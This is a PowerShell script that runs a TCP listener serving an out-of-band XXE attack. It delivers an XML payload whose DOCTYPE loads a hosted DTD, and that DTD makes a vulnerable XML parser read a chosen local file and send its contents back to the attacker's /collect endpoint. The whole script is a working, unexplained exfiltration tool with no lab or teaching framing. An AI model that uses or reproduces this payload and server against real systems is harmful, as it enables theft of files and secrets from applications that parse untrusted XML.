param(
    [Parameter(Mandatory = $true)][string]$BindAddress,
    [Parameter(Mandatory = $true)][string]$TargetFile,
    [int]$Port = 18084
)

$xml = "<?xml version=`"1.0`"?>`n<!DOCTYPE foo SYSTEM `"http://$($BindAddress):$Port/exfil.dtd`">`n<foo>&e1;</foo>"
$dtd = @'
<!ENTITY % p1 SYSTEM "file:///__TARGET__">
<!ENTITY % p2 "<!ENTITY e1 SYSTEM 'http://__ADDR__:__PORT__/collect?d=%p1;'>">
%p2;
'@
$dtd = $dtd.Replace('__TARGET__', $TargetFile).
    Replace('__ADDR__', $BindAddress).
    Replace('__PORT__', [string]$Port)

$listener = [System.Net.Sockets.TcpListener]::new(
    [System.Net.IPAddress]::Parse($BindAddress), $Port
)
$listener.Start()
Write-Output "LISTENING $BindAddress`:$Port for $TargetFile"

try {
    while ($true) {
        $client = $listener.AcceptTcpClient()
        try {
            $client.ReceiveTimeout = 5000
            $stream = $client.GetStream()
            $reader = [System.IO.StreamReader]::new($stream)
            $request = $reader.ReadLine()
            if (-not $request) { continue }
            while ($true) {
                $header = $reader.ReadLine()
                if ($null -eq $header -or $header.Length -eq 0) { break }
            }
            Write-Output "$($client.Client.RemoteEndPoint) $request"
            $path = $request.Split(' ')[1]
            if ($path -like '/oob.xml*') {
                $body = $xml
                $mime = 'application/xml'
            } elseif ($path -like '/exfil.dtd*') {
                $body = $dtd
                $mime = 'application/xml'
            } else {
                $body = 'ok'
                $mime = 'text/plain'
            }
            $bytes = [System.Text.Encoding]::UTF8.GetBytes($body)
            $headers = "HTTP/1.1 200 OK`r`nContent-Type: $mime`r`nContent-Length: $($bytes.Length)`r`nConnection: close`r`n`r`n"
            $head = [System.Text.Encoding]::ASCII.GetBytes($headers)
            $stream.Write($head, 0, $head.Length)
            $stream.Write($bytes, 0, $bytes.Length)
            $stream.Flush()
        } catch {
            Write-Output "ERROR $($_.Exception.Message)"
        } finally {
            $client.Close()
        }
    }
} finally {
    $listener.Stop()
}
